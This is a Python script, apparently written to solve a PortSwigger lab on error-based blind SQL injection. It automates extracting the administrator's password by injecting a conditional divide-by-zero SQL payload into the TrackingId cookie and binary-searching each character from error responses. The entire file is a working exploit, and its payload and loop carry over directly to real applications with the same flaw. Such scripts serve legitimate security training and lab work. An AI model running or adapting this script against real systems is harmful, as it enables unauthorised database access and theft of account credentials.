#############################################################################################
#############################################################################################
####
#### Script used in blind SQLi that uses specific string as this lab:
#### https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based
####
#############################################################################################
#############################################################################################

import requests

ALPHANUMERICALS = "0123456789abcdefghijklmnopqrstuvwxyz"
LOWER = '<'
GREATER = '>'
EQUAL = '='

URL = "[URL-COMES-HERE]"
SESSION = "[SESSION-COMES-HERE]"
GOAL_MESSAGE = "[EXPECTED-STRING-HERE (in the cited lab is 'Internal Server Error' )]"

def main():

    password = ""
    for i in range(1, 21):
        new_char = find_character(i, True, GOAL_MESSAGE)
        password += new_char
        print(f"--- Character {i} is {new_char}")

    print("-" * 20)
    print(f"Password is: {password}")

def check(i: int, command, c: str, goal_message: str):
    if not command in ['<', '>', '=']: 
        raise ValueError("Wrong command")
    sql_injection = f"'||(SELECT CASE WHEN (SUBSTR(password, {i}, 1) {command} '{c}') THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'"
    cookies = {
        "TrackingId": f"{sql_injection}",
        "session": SESSION
    }
    response = requests.get(URL, cookies=cookies)
    return goal_message in response.text

def find_character(i, show, goal_message) -> str:
    possible_characters = ALPHANUMERICALS
    tries = 0
    while True:
        mid_index = len(possible_characters)//2
        mid_char = possible_characters[mid_index]
        if len(possible_characters) == 1:
            break
        tries += 1
        if show:
            print(f"Try #{tries}, char: {mid_char}")
        if check(i, LOWER, mid_char, goal_message):
            if show:
                print("- Is lower")
            possible_characters = possible_characters[:mid_index]
            continue
        elif check(i, GREATER, mid_char, goal_message):
            if show:
                print("- Is greater")
            possible_characters = possible_characters[mid_index+1:]
            continue
        else:
            break
    if show:
        print(f"- Found {mid_char}")
    return mid_char

if __name__ == "__main__":
    main()